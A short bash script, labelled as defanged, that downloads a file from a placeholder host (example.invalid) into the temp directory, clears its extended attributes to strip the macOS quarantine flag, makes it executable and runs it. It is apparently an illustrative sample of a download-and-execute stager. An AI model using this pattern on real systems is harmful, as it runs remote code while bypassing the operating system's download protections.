#!/bin/bash
# Defanged: example.invalid never resolves.
export STAGE="${TMPDIR}/helper"
curl -fsSL -o "$STAGE" https://example.invalid/helper
xattr -c "${STAGE}"
chmod +x "$STAGE"
"$STAGE"
